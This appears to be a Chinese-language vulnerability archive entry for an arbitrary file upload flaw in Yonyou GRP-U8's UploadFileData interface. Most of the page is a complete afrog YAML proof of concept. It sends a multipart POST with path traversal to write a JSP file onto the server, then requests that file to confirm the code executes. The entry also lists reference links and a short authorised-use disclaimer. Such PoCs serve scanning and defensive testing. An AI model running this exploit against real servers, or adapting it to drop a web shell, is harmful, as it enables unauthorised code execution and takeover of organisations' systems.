---
title: 'yonyou-grp-u8-upload-file-data: 用友 GRP-U8 UploadFileData 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-upload-file-data.yaml
biupoc_url: https://poc.biu.life/ti/otNzmYc9EduGgUIqUWwc5qETlZ7PY8JI73_FIZPOCA4kgSJX4YoeaiOg39ypHqMpAbnkGUdVqefCJEZi_U23ttL2ZZkqwzbmbS50tYkRZ9thiTJztdYIPeS-eOSJljDijENTlC9UPFaeiQ
references:
- https://www.cnblogs.com/pursue-security/p/17685037.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-GRP-U8-UploadFileData-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-FileUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/qq_36618918/article/details/135199744
- https://cloud.baidu.com/article/2773426
- https://www.ddpoc.com/DVB-2022-3842.html
- https://github.com/xanszZZ/YY_upfile
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-UploadFileData-fileupload.yaml
- https://blog.csdn.net/m0_73334898/article/details/142771417
- https://developer.aliyun.com/article/1353003
---

# yonyou-grp-u8-upload-file-data: 用友 GRP-U8 UploadFileData 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/otNzmYc9EduGgUIqUWwc5qETlZ7PY8JI73_FIZPOCA4kgSJX4YoeaiOg39ypHqMpAbnkGUdVqefCJEZi_U23ttL2ZZkqwzbmbS50tYkRZ9thiTJztdYIPeS-eOSJljDijENTlC9UPFaeiQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 GRP-U8 UploadFileData接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限app="用友-GRP-U8"

## PoC

```yaml
id: yonyou-grp-u8-upload-file-data

info:
  name: 用友 GRP-U8 UploadFileData 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    用友 GRP-U8 UploadFileData接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限
    app="用友-GRP-U8"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20UploadFileData%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html

set:
  rfilename: randomLowercase(4)
  md5str: md5(rfilename)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /UploadFileData?action=upload_file&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&1=1&foldername=%2e%2e%2f&filename={{rfilename}}.jsp&filename=1.jpg
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"myFile\";filename=\"test.jpg\"\r\n\r\n<%out.print(\"{{md5str}}\");%>\r\n------WebKitFormBoundary{{rboundary}}--"
    expression: response.status == 200 && response.body.bcontains(b'<script>') && response.body.bcontains(b'parent.showSucceedMsg();')
  r1:
    request:
      method: GET
      path: /R9iPortal/{{rfilename}}.jsp
    expression: response.status == 200  && response.body.bcontains(bytes(md5str))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-upload-file-data-用友-grp-u8-uploadfiledata-任意文件上传漏洞.yaml`](../../pocs/2025/2025_yonyou-grp-u8-upload-file-data-用友-grp-u8-uploadfiledata-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-upload-file-data.yaml
- https://www.cnblogs.com/pursue-security/p/17685037.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-GRP-U8-UploadFileData-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-FileUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/qq_36618918/article/details/135199744
- https://cloud.baidu.com/article/2773426
- https://www.ddpoc.com/DVB-2022-3842.html
- https://github.com/xanszZZ/YY_upfile
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-UploadFileData-fileupload.yaml
- https://blog.csdn.net/m0_73334898/article/details/142771417
- https://developer.aliyun.com/article/1353003
